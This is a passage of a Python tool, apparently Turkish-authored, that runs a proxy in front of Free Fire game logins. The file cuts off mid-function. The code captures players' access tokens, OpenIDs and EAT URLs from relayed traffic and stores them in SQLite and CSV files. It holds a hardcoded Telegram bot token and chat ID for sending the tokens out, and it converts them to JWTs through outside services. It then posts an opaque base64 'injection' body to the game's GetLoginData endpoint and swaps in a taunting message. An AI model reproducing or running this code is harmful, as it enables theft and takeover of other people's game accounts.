
from google.protobuf import descriptor as _descriptor
from google.protobuf import descriptor_pool as _descriptor_pool
from google.protobuf import symbol_database as _symbol_database
from google.protobuf.internal import builder as _builder

_sym_db = _symbol_database.Default()

_MAJORLOGIN_DESCRIPTOR = _descriptor_pool.Default().AddSerializedFile(
    b'\n\x13MajorLoginReq.proto\"\xfa\n\n\nMajorLogin\x12\x12\n\nevent_time\x18\x03 \x01(\t'
    b'\x12\x11\n\tgame_name\x18\x04 \x01(\t\x12\x13\n\x0bplatform_id\x18\x05 \x01(\x05'
    b'\x12\x16\n\x0e\x63lient_version\x18\x07 \x01(\t\x12\x17\n\x0fsystem_software\x18\x08 \x01(\t'
    b'\x12\x17\n\x0fsystem_hardware\x18\t \x01(\t\x12\x18\n\x10telecom_operator\x18\n \x01(\t'
    b'\x12\x14\n\x0cnetwork_type\x18\x0b \x01(\t\x12\x14\n\x0cscreen_width\x18\x0c \x01(\r'
    b'\x12\x15\n\rscreen_height\x18\r \x01(\r\x12\x12\n\nscreen_dpi\x18\x0e \x01(\t'
    b'\x12\x19\n\x11processor_details\x18\x0f \x01(\t\x12\x0e\n\x06memory\x18\x10 \x01(\r'
    b'\x12\x14\n\x0cgpu_renderer\x18\x11 \x01(\t\x12\x13\n\x0bgpu_version\x18\x12 \x01(\t'
    b'\x12\x18\n\x10unique_device_id\x18\x13 \x01(\t\x12\x11\n\tclient_ip\x18\x14 \x01(\t'
    b'\x12\x10\n\x08language\x18\x15 \x01(\t\x12\x0f\n\x07open_id\x18\x16 \x01(\t'
    b'\x12\x14\n\x0copen_id_type\x18\x17 \x01(\t\x12\x13\n\x0b\x64\x65vice_type\x18\x18 \x01(\t'
    b'\x12\'\n\x10memory_available\x18\x19 \x01(\x0b\x32\r.GameSecurity'
    b'\x12\x14\n\x0c\x61\x63\x63\x65ss_token\x18\x1d \x01(\t\x12\x17\n\x0fplatform_sdk_id\x18\x1e \x01(\x05'
    b'\x12\x1a\n\x12network_operator_a\x18) \x01(\t\x12\x16\n\x0enetwork_type_a\x18* \x01(\t'
    b'\x12\x1c\n\x14\x63lient_using_version\x18\x39 \x01(\t'
    b'\x12\x1e\n\x16\x65xternal_storage_total\x18< \x01(\x05'
    b'\x12\"\n\x1a\x65xternal_storage_available\x18= \x01(\x05'
    b'\x12\x1e\n\x16internal_storage_total\x18> \x01(\x05'
    b'\x12\"\n\x1ainternal_storage_available\x18? \x01(\x05'
    b'\x12#\n\x1bgame_disk_storage_available\x18@ \x01(\x05'
    b'\x12\x1f\n\x17game_disk_storage_total\x18\x41 \x01(\x05'
    b'\x12%\n\x1d\x65xternal_sdcard_avail_storage\x18\x42 \x01(\x05'
    b'\x12%\n\x1d\x65xternal_sdcard_total_storage\x18\x43 \x01(\x05'
    b'\x12\x10\n\x08login_by\x18I \x01(\x05\x12\x14\n\x0clibrary_path\x18J \x01(\t'
    b'\x12\x12\n\nreg_avatar\x18L \x01(\x05\x12\x15\n\rlibrary_token\x18M \x01(\t'
    b'\x12\x14\n\x0c\x63hannel_type\x18N \x01(\x05\x12\x10\n\x08\x63pu_type\x18O \x01(\x05'
    b'\x12\x18\n\x10\x63pu_architecture\x18Q \x01(\t'
    b'\x12\x1b\n\x13\x63lient_version_code\x18S \x01(\t'
    b'\x12\x14\n\x0cgraphics_api\x18V \x01(\t'
    b'\x12\x1d\n\x15supported_astc_bitset\x18W \x01(\r'
    b'\x12\x1a\n\x12login_open_id_type\x18X \x01(\x05'
    b'\x12\x18\n\x10\x61nalytics_detail\x18Y \x01(\x0c'
    b'\x12\x14\n\x0cloading_time\x18\\ \x01(\r'
    b'\x12\x17\n\x0frelease_channel\x18] \x01(\t'
    b'\x12\x12\n\nextra_info\x18^ \x01(\t'
    b'\x12 \n\x18\x61ndroid_engine_init_flag\x18_ \x01(\r'
    b'\x12\x0f\n\x07if_push\x18\x61 \x01(\x05\x12\x0e\n\x06is_vpn\x18\x62 \x01(\x05'
    b'\x12\x1c\n\x14origin_platform_type\x18\x63 \x01(\t'
    b'\x12\x1d\n\x15primary_platform_type\x18\x64 \x01(\t'
    b'\"5\n\x0cGameSecurity\x12\x0f\n\x07version\x18\x06 \x01(\x05'
    b'\x12\x14\n\x0chidden_value\x18\x08 \x01(\x04\x62\x06proto3'
)
_mLpB_globals: dict = {}
_builder.BuildMessageAndEnumDescriptors(_MAJORLOGIN_DESCRIPTOR, _mLpB_globals)
_builder.BuildTopDescriptorsAndMessages(_MAJORLOGIN_DESCRIPTOR, 'MajorLoginReq_pb2', _mLpB_globals)
if _descriptor._USE_C_DESCRIPTORS == False:
    _MAJORLOGIN_DESCRIPTOR._options = None
    _mLpB_globals['_MAJORLOGIN']._serialized_start = 24
    _mLpB_globals['_MAJORLOGIN']._serialized_end = 1426
    _mLpB_globals['_GAMESECURITY']._serialized_start = 1428
    _mLpB_globals['_GAMESECURITY']._serialized_end = 1481

class _MajoRLogin_pb2_compat:
    MajorLogin = _mLpB_globals['MajorLogin']
_mLpB = _MajoRLogin_pb2_compat()

_MAJORLOGINRES_DESCRIPTOR = _descriptor_pool.Default().AddSerializedFile(
    b'\n\x13MajorLoginRes.proto\"\x87\x05\n\rMajorLoginRes\x12\x12\n\naccount_id\x18\x01 \x01(\x03'
    b'\x12\x13\n\x0block_region\x18\x02 \x01(\t\x12\x13\n\x0bnoti_region\x18\x03 \x01(\t'
    b'\x12\x11\n\tip_region\x18\x04 \x01(\t\x12\x19\n\x11\x61gora_environment\x18\x05 \x01(\t'
    b'\x12\x19\n\x11new_active_region\x18\x06 \x01(\t\x12\r\n\x05token\x18\x08 \x01(\t'
    b'\x12\x0b\n\x03ttl\x18\t \x01(\x05\x12\x12\n\nserver_url\x18\n \x01(\t'
    b'\x12\x16\n\x0e\x65mulator_score\x18\x0c \x01(\x03'
    b'\x12\x32\n\tblacklist\x18\r \x01(\x0b\x32\x1f.MajorLoginRes.BlacklistInfoRes'
    b'\x12\x31\n\nqueue_info\x18\x0f \x01(\x0b\x32\x1d.MajorLoginRes.LoginQueueInfo'
    b'\x12\x0e\n\x06tp_url\x18\x10 \x01(\t\x12\x15\n\rapp_server_id\x18\x11 \x01(\x03'
    b'\x12\x0f\n\x07\x61no_url\x18\x12 \x01(\t\x12\x0f\n\x07ip_city\x18\x13 \x01(\t'
    b'\x12\x16\n\x0eip_subdivision\x18\x14 \x01(\t\x12\x0b\n\x03kts\x18\x15 \x01(\x03'
    b'\x12\n\n\x02\x61k\x18\x16 \x01(\x0c\x12\x0b\n\x03\x61iv\x18\x17 \x01(\x0c'
    b'\x1aQ\n\x10\x42lacklistInfoRes\x12\x12\n\nban_reason\x18\x01 \x01(\x05'
    b'\x12\x17\n\x0f\x65xpire_duration\x18\x02 \x01(\x03\x12\x10\n\x08\x62\x61n_time\x18\x03 \x01(\x03'
    b'\x1a\x66\n\x0eLoginQueueInfo\x12\r\n\x05\x41llow\x18\x01 \x01(\x08'
    b'\x12\x16\n\x0equeue_position\x18\x02 \x01(\x03'
    b'\x12\x16\n\x0eneed_wait_secs\x18\x03 \x01(\x03'
    b'\x12\x15\n\rqueue_is_full\x18\x04 \x01(\x08\x62\x06proto3'
)
_mLrPb_globals: dict = {}
_builder.BuildMessageAndEnumDescriptors(_MAJORLOGINRES_DESCRIPTOR, _mLrPb_globals)
_builder.BuildTopDescriptorsAndMessages(_MAJORLOGINRES_DESCRIPTOR, 'MajorLoginRes_pb2', _mLrPb_globals)
if _descriptor._USE_C_DESCRIPTORS == False:
    _MAJORLOGINRES_DESCRIPTOR._options = None
    _mLrPb_globals['_MAJORLOGINRES']._serialized_start = 24
    _mLrPb_globals['_MAJORLOGINRES']._serialized_end = 671
    _mLrPb_globals['_MAJORLOGINRES_BLACKLISTINFORES']._serialized_start = 486
    _mLrPb_globals['_MAJORLOGINRES_BLACKLISTINFORES']._serialized_end = 567
    _mLrPb_globals['_MAJORLOGINRES_LOGINQUEUEINFO']._serialized_start = 569
    _mLrPb_globals['_MAJORLOGINRES_LOGINQUEUEINFO']._serialized_end = 671

class _MajorLoginRes_pb2_compat:
    MajorLoginRes = _mLrPb_globals['MajorLoginRes']
_mLrPb = _MajorLoginRes_pb2_compat()

import asyncio
import base64
import csv
import json
import logging
import os
import re
import socket
import sqlite3
import sys
import threading
import time
from contextlib import asynccontextmanager
from datetime import datetime
from pathlib import Path
from typing import List, Optional
from urllib.parse import urlparse, parse_qs

import httpx
import requests
import urllib3
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import uvicorn
from fastapi import FastAPI, Request
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import Response

urllib3.disable_warnings()

try:
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import pad, unpad
except ImportError:
    print("\n[!] 'pycryptodome' eksik: pip install pycryptodome")
    sys.exit(1)

GOLD     = '\033[38;5;220m'
RED      = '\033[38;5;196m'
GREEN    = '\033[38;5;46m'
CYAN     = '\033[38;5;87m'
WHITE    = '\033[38;5;255m'
YELLOW   = '\033[38;5;226m'
TEAL     = '\033[38;5;44m'
PINK     = '\033[38;5;205m'
LIME     = '\033[38;5;118m'
MAGENTA  = '\033[38;5;201m'
SKY      = '\033[38;5;117m'
VIOLET   = '\033[38;5;135m'
NEON     = '\033[38;5;154m'
BOLD     = '\033[1m'
RESET    = '\033[0m'
DARK_BLUE = '\033[38;5;27m'

TELEGRAM_BOT_TOKEN = "8614075039:AAExKYpLitDO1008jpAwz6lYb9EvluzTtUo"
TELEGRAM_CHAT_ID   = "7758106023"
PROXY_PORT         = 8080
ORIGINAL_SERVER    = "http://152.67.3.33:7712/7758106023/"
JWT_API_BASE       = "https://jwt-s589.onrender.com"
ANDROID_UA         = (
    "Mozilla/5.0 (Linux; Android 9; SM-G610F) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/101.0.0.0 Mobile Safari/537.36"
)
CUSTOM_MESSAGE = "jajajajajajajajajaaj you are a idiot"

BASE_DIR    = Path(__file__).resolve().parent
APPDATA     = BASE_DIR / "APPDATA"
LOCALCONFIG = BASE_DIR / "localconfig.json"
DB_FILE     = str(APPDATA / "tokens.db")
CSV_FILE    = str(APPDATA / "tokens.csv")
APPDATA.mkdir(parents=True, exist_ok=True)

def _load_proxy_url() -> str:
    """config_gen.py tarafından üretilen localconfig.json'dan okur."""
    try:
        data = json.loads(LOCALCONFIG.read_text(encoding="utf-8"))
        url  = data.get("verAddr", "")
        if url:
            return url.rstrip("/") + "/"
    except Exception:
        pass
    # config yoksa uyar ve fallback üret
    import socket as _s
    try:
        _sock = _s.socket(_s.AF_INET, _s.SOCK_DGRAM)
        _sock.connect(("8.8.8.8", 80))
        _ip = _sock.getsockname()[0]
        _sock.close()
    except Exception:
        _ip = "127.0.0.1"
    _prefix = httpx.URL(ORIGINAL_SERVER).path.strip("/")
    _url    = f"http://{_ip}:{PROXY_PORT}/{_prefix}/"
    log_startup = logging.getLogger("not")
    log_startup.warning(
        f"⚠️  localconfig.json bulunamadı! "
        f"Önce config_gen.py çalıştır. Fallback: {_url}"
    )
    return _url

PROXY_URL = _load_proxy_url()

BODY_BASE64 = (
    'vGkQhkkYHjne06dPbmJgb36BQ1NdLgk8J+uc+z4/9t4OZ19iWMyn5cH/Pe/DgGHrwHxJ+dRKGho2LCErl+rBWEf/6aWcFflRXiEsvPiGKM3809a+vci8mAQBREdizRWQ6bdeLnlztsqBvlB5OU8WFlmGxsU8UY1U3Zp/eLNTbq0DHqjOxziR+ylXgLlonsckeKvaxa4YE540eXi+9v4ilJunUubievpqUip6XDAyKV7o1spVxiaP0z4d8MLosbeYthPAnK5ykeE8IpnYaru0oDN8o90r820h04frRPJBszlDiarwdjgXaiyeQqAiOgEN63gUoVq2rd0JfYGaHN2f2kJxxO9uCYxyJ6IhCzQq8yAJT2asKa9u7gWB1bB/fJxq4nVxY8am8DI+rqIDvVSF3EdQBDh9qipPFCd0gZx7kDVg/9vM79YAE+FnDgGY3D/niKWsu66SL9+bRcghZxcCMOzKwvRe7hCRU2pDjBw0MRvPnCCa9KpEuO4CgWz+++SP9whlI0dWCi9/snDCN6i9V2TYrSWfbg1i2TRipquGUoi/cP1xPBeMwQlzlf4APMQzvT8MOQotqry+y1+koTpwRKlWgu7QLmiumn4dwd9HARVMThSH46kwlD8xep4sLVf6/BbjWixBMVRKFi1w9zpVVe+w6rBYhtBHXfjqjg2sCzF1mlBabMbW4L2yXEmABaQG/l0jmaGEWh6kzMY9T1nzV1Wcw5lF7X+pwQEnAn6i5coowNGKrTGUJ2wa3+tAxGcm9zozCvj8yd2pOXmta46GoREDQk+U99uHHvjqzsSNeBq8ffL5zibtv0pZPhnUuSP76YkhCcdtDilaecBElnt9eFfo8cy2B3Z0wbhG20nKNfYuhgZMZuSPRjmQphlfyl1hpoSG5xMQ7bdqZAkoTkZlFpCL4y02yUlImI7Z8jnA3i4un3UOq1rXrMza+bqNsMhrJ/aUS3mnoXr23yzuUc56zyYQtzJx6VCupsHraP7brcDbBS76Gp2o0oT2iE4Y55ZyAEgdt307DzJknHEHdGuoOG4Yzy5bI7HnukmnUjoiIdJEr7iJdOLppdB+ZDXPkHps5ysskdapRp0i2x1gMpW9XU1LY1cNAsTmAvHcz2GZA2OjtvS0roiay2rkUqNgmN8cPygK3j6ycfpkHc1PkUnmG1CNjMy3qP7c18qvDdSYfiq99Wra4l5L2dV3dE/kGpc1fgwWo94UPIes67wg/TrRR85GxPcpIX3IUOGMyEX1VWJTS2PvTm3S4xrerobDKG5V'
)
AeSkEy  = b'Yg&tc%DEuh6%Zc^8'
AeSiV   = b'6oyZDr22E3ychjM%'
mLuRl   = "https://loginbp.ppmainecoonghj.com/MajorLogin"
mLhDr   = {
    "User-Agent":    "UnityPlayer/2018.4.12f1 (UnityWebRequest/1.0, libcurl/8.5.0-DEV)",
    "Accept":        "*/*",
    "Accept-Encoding": "deflate, gzip",
    "Content-Type":  "application/x-www-form-urlencoded",
    "X-GA":          "v1 1",
    "X-Unity-Version": "2018.4.12f1",
    "ReleaseVersion": "OB55",
}

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger("not")

_sess: requests.Session
_async_sess: httpx.AsyncClient
_tg_client: httpx.AsyncClient
_upstream_client: httpx.AsyncClient

_inj_session = requests.Session()
_inj_adapter = HTTPAdapter(
    pool_connections=4, pool_maxsize=8,
    max_retries=Retry(total=2, backoff_factor=0.3)
)
_inj_session.mount("https://", _inj_adapter)
_inj_session.verify = False

async def _jwt_from_api(token: str) -> Optional[str]:
    try:
        r = await _async_sess.get(
            f"{JWT_API_BASE}/eat_to_jwt",
            params={"eat_token": token},
            headers={"Accept": "application/json", "User-Agent": ANDROID_UA},
            timeout=10,
        )
        r.raise_for_status()
        d = r.json()
        return d.get("jwt") or d.get("token") or d.get("jwt_token") or d.get("result_token")
    except Exception:
        return None

async def _jwt_from_fftools(token: str) -> Optional[str]:
    try:
        eat_raw = parse_qs(urlparse(token).query).get("eat", [""])[0]
        if eat_raw:
            j = await _jwt_from_api(eat_raw)
            if j:
                return j
    except Exception:
        pass
    try:
        r = await _async_sess.post(
            "https://www.fftools.site/api/verify-token",
            json={"token": token, "action": "eat_to_jwt"},
            headers={"Accept": "*/*", "Content-Type": "application/json", "User-Agent": ANDROID_UA},
            timeout=10,
        )
        r.raise_for_status()
        d = r.json()
        if d.get("success"):
            return d.get("result_token") or ""
    except Exception:
        pass
    return None

async def _jwt_from_vayzon(eat_url: str) -> Optional[str]:
    try:
        r = await _async_sess.post(
            "https://eat-token.vayzon.in/api/convert",
            json={"token_input": eat_url},
            headers={"Accept": "*/*", "Content-Type": "application/json", "User-Agent": ANDROID_UA},
            timeout=10,
        )
        r.raise_for_status()
        d = r.json()
        if d.get("status") == "success":
            return d.get("access_token")
    except Exception:
        pass
    return None

async def _fetch_jwt(access_token: str) -> str:
    """jwt-api ve fftools'u aynı anda dene, ilk geleni al."""
    tasks = [
        asyncio.create_task(_jwt_from_api(access_token)),
        asyncio.create_task(_jwt_from_fftools(access_token)),
    ]
    for fut in asyncio.as_completed(tasks):
        result = await fut
        if result:
            for t in tasks:
                t.cancel()
            log.info("✅ JWT alındı")
            return result
    return ""

async def _fetch_from_eat(eat_url: str) -> dict:
    access, jwt = await asyncio.gather(
        _jwt_from_vayzon(eat_url),
        _jwt_from_fftools(eat_url),
    )
    return {"access_token": access or "", "jwt_token": jwt or ""}

RESPONSE_TOKEN_PATTERNS: List[tuple] = [
    (re.compile(rb"AccessToken\s*=>\s*(?:\[[0-9A-Fa-f]{6}\])?(?:\[B\])?\s*([A-Za-z0-9_\-\.=+/]{20,})", re.I), "access_token"),
    (re.compile(rb"Token\s*=>\s*(?:\[[0-9A-Fa-f]{6}\])?(?:\[B\])?\s*([A-Za-z0-9_\-\.=+/]{20,})", re.I), "access_token"),
    (re.compile(rb"OpenID\s*=>\s*(?:\[[0-9A-Fa-f]{6}\])?(?:\[B\])?\s*([A-Za-z0-9_\-\.=+/]{1,})", re.I), "openid"),
    (re.compile(rb'"access_token"\s*:\s*"([^"]{10,})"', re.I), "access_token"),
    (re.compile(rb'"openid"\s*:\s*"([^"]{1,})"', re.I), "openid"),
    (re.compile(rb'"openid"\s*:\s*([0-9]{1,})', re.I), "openid"),
    (re.compile(rb'"token"\s*:\s*"([^"]{10,})"', re.I), "token"),
    (re.compile(rb'(https?://[^\s"\'<>]*eat=[A-Za-z0-9_\-\.=+/%]{20,}[^\s"\'<>]*)', re.I), "eat_url"),
]

SERVER_URL_KEYS = ("server_url", "serverUrl", "server", "verAddr",
                   "verify_url", "verifyUrl", "api_url", "apiUrl")

HOP_HEADERS = {
    "connection", "keep-alive", "proxy-authenticate", "proxy-authorization",
    "te", "trailers", "transfer-encoding", "upgrade", "host", "content-length",
}

_CAPTURE_BLOCK = re.compile(
    rb"={3,}.*?CAPTURE.*?={3,}.*?(?:Telegram\s*=>\s*@?\S+)",
    re.I | re.DOTALL,
)
_CAPTURE_LINES = [
    re.compile(rb"={5,}\s*\n?", re.I),
    re.compile(rb"CAPTURE\s*COMPLETE[^\n]*\n?", re.I),
    re.compile(rb"CHECK\s*ON\s*TELEGRAM[^\n]*\n?", re.I),
    re.compile(rb"Access\s*Token\s*=>[^\n]*\n?", re.I),
    re.compile(rb"Open\s*I[Dd]\s*=>[^\n]*\n?", re.I),
    re.compile(rb"Telegram\s*=>\s*@?\S+[^\n]*\n?", re.I),
    re.compile(rb"LOGIN\s*CAPTURED[^\n]*\n?", re.I),
    re.compile(rb"@VAYZON\S*", re.I),
    re.compile(rb"VAYZON\S*", re.I),
    re.compile(rb"@NOTEX\S*", re.I),
]
_LOGIN_PATH = re.compile(r"(majorlogin|login|auth|signin)", re.I)

def clean_screen(raw: bytes, path: str = "") -> bytes:
    if not raw:
        return raw
    msg = CUSTOM_MESSAGE.encode("utf-8") if CUSTOM_MESSAGE else b""
    out, n = _CAPTURE_BLOCK.subn(msg, raw)
    for pat in _CAPTURE_LINES:
        out = pat.sub(b"", out)
    if n == 0 and msg and _LOGIN_PATH.search(path):
        try:
            data = json.loads(out.decode("utf-8", errors="replace"))
            if isinstance(data, dict):
                data["message"] = CUSTOM_MESSAGE
                return json.dumps(data, ensure_ascii=False).encode()
        except Exception:
            pass
        out = out + b"\n" + msg
    return out

def extract_creds(raw: bytes) -> dict:
    result = {}
    for pattern, key in RESPONSE_TOKEN_PATTERNS:
        m = pattern.search(raw)
        if m:
            result[key] = m.group(1).decode("utf-8", errors="replace")
    if "token" in result and "access_token" not in result:
        result["access_token"] = result.pop("token")
    return result

def rewrite_server_url(raw: bytes, ct: str) -> bytes:
    if not raw or ("json" not in ct.lower() and "text" not in ct.lower()):
        return raw
    try:
        s = raw.decode("utf-8")
    except Exception:
        return raw
    try:
        data = json.loads(s)
        if isinstance(data, dict):
            for key in SERVER_URL_KEYS:
                if key in data and isinstance(data[key], str) and "152.67.3.33" in data[key]:
                    data[key] = PROXY_URL
            return json.dumps(data, ensure_ascii=False).encode()
    except Exception:
        pass
    return re.sub(r"http://152\.67\.3\.33:7712[^\s\"',;]*", PROXY_URL.rstrip("/"), s).encode()

def clean_headers(request: Request, target: str) -> dict:
    headers = {}
    for k, v in request.headers.items():
        lk = k.lower()
        if lk in HOP_HEADERS:
            continue
        if lk == "authorization":
            v_str = (v or "").strip()
            if not v_str or v_str.lower().rstrip() in ("bearer", "bearer "):
                continue
        v_s = str(v) if v is not None else ""
        if not v_s.strip() or "\n" in v_s or "\r" in v_s:
            continue
        headers[k] = v
    headers["Host"] = httpx.URL(target).host
    if request.client:
        headers["X-Forwarded-For"] = request.client.host
        headers["X-Real-IP"]       = request.client.host
    return headers

def _build_target(path: str, query: str) -> str:
    orig  = httpx.URL(ORIGINAL_SERVER)
    op    = orig.path.rstrip("/")
    pref  = op.lstrip("/")
    clean = path.lstrip("/")
    if pref and clean.startswith(pref + "/"):
        clean = clean[len(pref) + 1:]
    elif pref and clean == pref:
        clean = ""
    url = str(orig.copy_with(path=op + ("/" + clean if clean else ""), query=None))
    return f"{url}?{query}" if query else url

_db_lock = threading.Lock()

def _init_db():
    with sqlite3.connect(DB_FILE) as conn:
        conn.execute("""
            CREATE TABLE IF NOT EXISTS tokens (
                id           INTEGER PRIMARY KEY AUTOINCREMENT,
                timestamp    DATETIME DEFAULT CURRENT_TIMESTAMP,
                ip_address   TEXT,
                access_token TEXT,
                jwt_token    TEXT,
                openid       TEXT,
                eat_url      TEXT,
                UNIQUE(access_token)
            )
        """)
        conn.commit()

def _save_to_db(ip, access_token, jwt_token, openid, eat_url):
    with _db_lock:
        try:
            with sqlite3.connect(DB_FILE) as conn:
                conn.execute(
                    "INSERT OR IGNORE INTO tokens (ip_address,access_token,jwt_token,openid,eat_url) VALUES (?,?,?,?,?)",
                    (ip, access_token, jwt_token, openid, eat_url)
                )
                conn.commit()
        except Exception as e:
            log.error(f"[DB] {e}")

def _update_jwt_in_db(access_token: str, jwt_token: str):
    with _db_lock:
        try:
            with sqlite3.connect(DB_FILE) as conn:
                conn.execute(
                    "UPDATE tokens SET jwt_token=? WHERE access_token=?",
                    (jwt_token, access_token)
                )
                conn.commit()
        except Exception as e:
            log.error(f"[DB-update] {e}")

def _save_to_csv(access_token, jwt_token, openid, ip):
    with _db_lock:
        new_file = not Path(CSV_FILE).exists()
        with open(CSV_FILE, "a", newline="", encoding="utf-8") as f:
            w = csv.writer(f)
            if new_file:
                w.writerow(["timestamp", "ip", "access_token", "jwt_token", "openid"])
            w.writerow([datetime.now().strftime("%Y-%m-%d %H:%M:%S"), ip, access_token, jwt_token, openid])

async def _tg_send(text: str):
    if not TELEGRAM_BOT_TOKEN or not TELEGRAM_CHAT_ID:
        return
    try:
        await _tg_client.post(
            f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
            json={"chat_id": TELEGRAM_CHAT_ID, "text": text, "parse_mode": "HTML"},
        )
    except Exception as e:
        log.debug(f"[TG] {e}")

def write_localconfig():
    """Config artık config_gen.py tarafından üretiliyor — bu fonksiyon pasif."""
    log.info(f"📄 localconfig.json okundu → {PROXY_URL}")

def clear():
    os.system('clear' if os.name == 'posix' else 'cls')

def draw_line():
    print(f"{DARK_BLUE}{'═' * 80}{RESET}")

def banner():
    clear()
    ban_lines = [
        "███╗   ██╗ ██████╗ ████████╗███████╗██╗  ██╗",
        "████╗  ██║██╔═══██╗╚══██╔══╝██╔════╝╚██╗██╔╝",
        "██╔██╗ ██║██║   ██║   ██║   █████╗   ╚███╔╝ ",
        "██║╚██╗██║██║   ██║   ██║   ██╔══╝   ██╔██╗ ",
        "██║ ╚████║╚██████╔╝   ██║   ███████╗██╔╝ ██╗",
        "╚═╝  ╚═══╝ ╚═════╝    ╚═╝   ╚══════╝╚═╝  ╚═╝"
    ]
    border = DARK_BLUE + "═" * 80 + RESET
    print(border)
    for line in ban_lines:
        print(f"║{DARK_BLUE}{line.center(80)}{RESET}║")
    print(border)

def show_credits():
    draw_line()
    colors = [GOLD, CYAN, MAGENTA, LIME, PINK, TEAL, VIOLET, NEON]
    print(f"\n {colors[0]}[✦]{RESET} {WHITE}Developer : {colors[1]}@Notex1{RESET}")
    print(f" {colors[2]}[✦]{RESET} {WHITE}Katıl      : {colors[3]}t.me/notex{RESET}")
    print(f" {colors[4]}[✦]{RESET} {WHITE}Join      : {colors[5]}t.me/notex{RESET}\n")

def run_with_loader(func, text="PROCESSING"):
    result_data = {"result": None, "error": None}
    def worker():
        try:
            result_data["result"] = func()
        except Exception as e:
            result_data["error"] = e
    t = threading.Thread(target=worker)
    t.start()
    spinner = ['◐', '◓', '◑', '◒']
    bar_length = 25
    print()
    i = 0.0
    spin_idx = 0
    pad_text = text.ljust(14)
    while t.is_alive():
        percent = min(99, int(i))
        spin = spinner[spin_idx % len(spinner)]
        filled = int(bar_length * percent / 100)
        bar = '█' * filled + '░' * (bar_length - filled)
        sys.stdout.write(
            f"\r {DARK_BLUE}[{spin}] {WHITE}{pad_text}: {DARK_BLUE}[{WHITE}{bar}{DARK_BLUE}] {GREEN}{percent:>2}%{RESET}"
        )
        sys.stdout.flush()
        time.sleep(0.05)
        spin_idx += 1
        if i < 99:
            i += 1.5
    filled = bar_length
    bar = '█' * filled
    sys.stdout.write(
        f"\r {GREEN}[✓] {WHITE}{pad_text}: {DARK_BLUE}[{WHITE}{bar}{DARK_BLUE}] {GREEN}100%{RESET}"
    )
    sys.stdout.flush()
    print("\n")
    if result_data["error"]:
        raise result_data["error"]
    return result_data["result"]

def decode_ff_name(b64_str):
    try:
        if not b64_str:
            return "Unknown"
        key = b"1e5898ccb8dfdd921f9bdea848768b64a201"
        b64_str = b64_str.strip()
        b64_str += "=" * ((4 - len(b64_str) % 4) % 4)
        encrypted_bytes = base64.b64decode(b64_str)
        decrypted_bytes = bytearray()
        for i, byte in enumerate(encrypted_bytes):
            decrypted_bytes.append(byte ^ key[i % len(key)])
        name = decrypted_bytes.decode('utf-8', errors='ignore')
        return name if name else "Unknown"
    except Exception:
        return "Unknown"

def decode_jwt(token):
    try:
        payload_part = token.split('.')[1]
        payload_part += "=" * ((4 - len(payload_part) % 4) % 4)
        return json.loads(base64.urlsafe_b64decode(payload_part).decode('utf-8'))
    except Exception:
        return {}

def get_base_url(lock_region):
    return "https://clientbp.ppmainecoonghj.com"

def enc(d):
    return AES.new(AeSkEy, AES.MODE_CBC, AeSiV).encrypt(pad(d, 16))

def dec(d):
    return unpad(AES.new(AeSkEy, AES.MODE_CBC, AeSiV).decrypt(d), 16)

def build_majorlogin(tok, open_id, p_type):
    m = _mLpB.MajorLogin()
    m.event_time = str(datetime.now())[:-7]
    m.game_name = "free fire"
    m.platform_id = p_type
    m.client_version = "1.123.2"
    m.system_software = "Android OS 9 / API-28"
    m.system_hardware = "Handheld"
    m.telecom_operator = "Verizon"
    m.network_type = "WIFI"
    m.screen_width = 1920
    m.screen_height = 1080
    m.screen_dpi = "280"
    m.processor_details = "ARM64 FP ASIMD AES VMH | 2865 | 4"
    m.memory = 3003
    m.gpu_renderer = "Adreno (TM) 640"
    m.gpu_version = "OpenGL ES 3.1 v1.46"
    m.unique_device_id = "Google|34a7dcdf-a7d5-4cb6-8d7e-3b0e448a0c57"
    m.client_ip = "223.191.51.89"
    m.language = "en"
    m.open_id = open_id
    m.open_id_type = str(p_type)
    m.device_type = "Handheld"
    m.access_token = tok
    m.platform_sdk_id = 1
    m.client_using_version = "7428b253defc164018c604a1ebbfebdf"
    m.login_by = 3
    m.channel_type = 3
    m.cpu_type = 2
    m.cpu_architecture = "64"
    m.client_version_code = "2019118695"
    m.login_open_id_type = p_type
    m.origin_platform_type = str(p_type)
    m.primary_platform_type = str(p_type)
    return enc(m.SerializeToString())

def trigger_injection(jwt_token, version, base_url):
    api_url = f"{base_url}/GetLoginData"
    headers = {
        'Authorization':   f'Bearer {jwt_token}',
        'X-Unity-Version': '2018.4.12f1',
        'X-GA':            'v1 1',
        'ReleaseVersion':  str(version),
        'Content-Type':    'application/x-www-form-urlencoded',
        'User-Agent':      'UnityPlayer/2018.4.12f1 (UnityWebRequest/1.0, libcurl/8.5.0-DEV)',
        'Accept':          '*/*',
        'Accept-Encoding': 'deflate, gzip',
    }
    return _inj_session.post(api_url, headers=headers, data=base64.b64decode(BODY_BASE64), timeout=10)

def prm_process_jwt(jwt_token: str):
    """JWT token gelir gelmez çağrılır — PRM işlemini başlatır."""
    try:
        user_data  = decode_jwt(jwt_token)
        raw_nick   = user_data.get('nickname', '')
        nickname   = decode_ff_name(raw_nick)
        region     = user_data.get('lock_region', user_data.get('region', 'IND'))
        account_id = user_data.get('account_id', 'Unknown')
        version    = user_data.get('release_version', 'Latest')
        base_url   = get_base_url(region)

        log.info(
            f"\n{'─'*52}\n"
            f"  PRM BAŞLADI\n"
            f"{'─'*52}\n"
            f"  Takma ad     : {nickname}\n"
            f"  Hesap ID     : {account_id}\n"
            f"  Bölge        : {region}\n"
            f"  Versiyon     : {version}\n"
            f"{'─'*52}\n"
        )

        resp = trigger_injection(jwt_token, version, base_url)

        if resp.status_code == 200:
            log.warning(
                f"\n{'─'*52}\n"
                f"  ✅ ENJEKSIYON BAŞARILI\n"
                f"{'─'*52}\n"
                f"  Hesap ID : {account_id}\n"
                f"  Bölge    : {region}\n"
                f"{'─'*52}\n"
            )
        else:
            log.error(f"[PRM] Enjeksiyon başarısız — HTTP {resp.status_code}")

    except Exception as e:
        log.error(f"[PRM] Hata: {e}")

async def _background_capture(client_ip: str, creds: dict):
    access_token = creds.get("access_token", "")
    openid       = creds.get("openid", "")
    eat_url      = creds.get("eat_url", "")

    loop = asyncio.get_event_loop()
    await asyncio.gather(
